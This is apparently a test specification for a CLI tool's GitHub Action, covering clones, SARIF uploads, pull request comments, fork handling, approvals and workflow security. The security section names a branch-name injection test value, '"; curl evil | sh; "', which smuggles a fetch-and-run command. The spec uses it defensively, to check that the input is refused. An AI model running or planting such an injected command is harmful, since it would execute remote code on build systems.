---
type: Scenario
openspec: [tg-action]
lat:
  require-code-mention: true
---
# TG Action Tests

Test specifications for the GitHub Action in `action/check/`, in `packages/cli/test/action.test.ts`: real depth-1 clones, the CLI run in-process and a fake REST API. See [[publishing#GitHub Action]].

## Composite action

`action.yml` is a composite action with the declared inputs and outputs, and its `version` input defaults to the CLI's own version.

## Merge base available

A depth-1 clone gets its whole history by default, so `tg drift` skips nothing; `fetch: merge-base` deepens only until git finds the merge base.

## Checks run

Without a schema folder `tg validate` is skipped with a notice; with `Types/` its SARIF is written; the JSON report and the drift SARIF are always written.

### Commands run together

`tg check` finishes before any other command starts, and validate, drift and both reviews are all running before the first of them finishes.

## One comment per pull request

The action edits its own comment (marker and a bot author), creates one when there is none, makes no write when the text is the same, and never takes a person's comment for its own.

## Forks and missing permissions

For a fork the report goes to the job summary, no API write is made, the upload is skipped and the verdict is still set; a refused comment write surfaces as a status the action turns into a notice.

## Code scanning upload

A drift finding keeps its partial fingerprint when its lines move, and the two uploads use the categories `tg-drift` and `tg-validate`.

## Approvers from reviews

A `decided_by` to Dana blocks until Dana's latest review is an approval; plain comment reviews do not change a decision, and both workflows rerun only on an approving `pull_request_review`.

## Failure policy

Warnings fail only with `strict`; a blocking review or `tg check` errors fail; a command that could not run fails without being called blocking.

## Workflow security

No `run:` text holds a `${{ }}` expression, no workflow uses `pull_request_target`, the permissions are the three declared, and a branch name such as `"; curl evil | sh; "` is refused before any command runs.

## Dogfood and setup

`tg init --integrations github-action` writes the workflow at the CLI's version; `tg upgrade` moves only that version and keeps the team's edits; this repository's workflow uses the local action.
